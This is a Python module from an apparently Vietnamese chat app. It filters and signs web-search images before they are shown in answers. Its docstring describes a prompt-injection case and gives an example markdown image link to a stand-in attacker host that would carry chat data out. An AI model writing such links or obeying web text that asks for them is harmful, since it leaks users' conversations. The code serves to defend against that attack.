"""Ảnh tìm được trên web để hiện trong câu trả lời ở tab Trò chuyện (27/12/2026, theo Claude).

Grok (``web_search`` với ``enable_image_search``) viết ảnh thành ``![tên bài](địa chỉ ảnh)`` trong câu trả lời, và mỗi ảnh
lấy từ kết quả tìm kiếm có một ``url_citation`` tên ``img-1``, ``img-2``… (đã thử thật). Chỉ ảnh có dấu đó mới được hiện:
một trang web xấu có thể dặn Peto viết ``![x](https://ke-xau/?du-lieu=…)`` để lấy trộm nội dung đoạn chat, và địa chỉ như
vậy không có dấu.

Ảnh nằm chung danh sách ``sources`` với ``kind: "image"``, nên đi theo mọi đường sẵn có của nguồn (SSE, lưu, chia sẻ, tách
nhánh). Trình duyệt không tải thẳng từ trang lạ mà qua ``src`` đã ký (features/chat/web_images.py)."""
from __future__ import annotations

from base64 import urlsafe_b64decode, urlsafe_b64encode
import binascii
import hashlib
import hmac
import re
import secrets

from core import config

PATH = '/api/web-images'
MAX_IMAGES = 12
_MARK = re.compile(r'img-\d{1,4}')
_KEY = hmac.new((config.SESSION_SECRET or secrets.token_urlsafe(32)).encode(), b'peto-web-image', hashlib.sha256).digest()


def _signature(url: str) -> str:
    return hmac.new(_KEY, url.encode(), hashlib.sha256).hexdigest()[:32]


def signed_src(url: str) -> str:
    """Đường dẫn ảnh trên máy chủ Peto. Chữ ký là quyền xem: chỉ địa chỉ do kết quả tìm ảnh đưa ra mới có."""
    return f"{PATH}/{_signature(url)}/{urlsafe_b64encode(url.encode()).decode().rstrip('=')}"


def signed_url(signature: str, token: str) -> str | None:
    """Địa chỉ gốc nếu chữ ký đúng."""
    try:
        url = urlsafe_b64decode(token + '=' * (-len(token) % 4)).decode()
    except (binascii.Error, UnicodeDecodeError, ValueError):
        return None
    return url if signature.isascii() and hmac.compare_digest(signature, _signature(url)) else None


def _alt(url: str, text: str) -> str:
    end = text.find(f']({url}')
    start = text.rfind('![', 0, end) if end >= 0 else -1
    return ' '.join(re.sub(r'\\([\[\]\\])', r'\1', text[start + 2:end]).split()) if start >= 0 else ''


def found_image(annotation: dict, text: str) -> dict | None:
    """Ảnh của một dấu ``img-N``; dấu trích nguồn thường thì None."""
    title, url = annotation.get('title'), annotation.get('url')
    if not (isinstance(title, str) and _MARK.fullmatch(title.strip()) and isinstance(url, str)):
        return None
    return {'url': url, 'title': _alt(url, text), 'kind': 'image'}


def without_images(sources) -> list[dict]:
    """Các trang nguồn, bỏ ảnh: dùng để đếm nguồn và gửi lại cho model (ảnh đã nằm trong chữ của câu trả lời)."""
    return [source for source in sources if source.get('kind') != 'image']
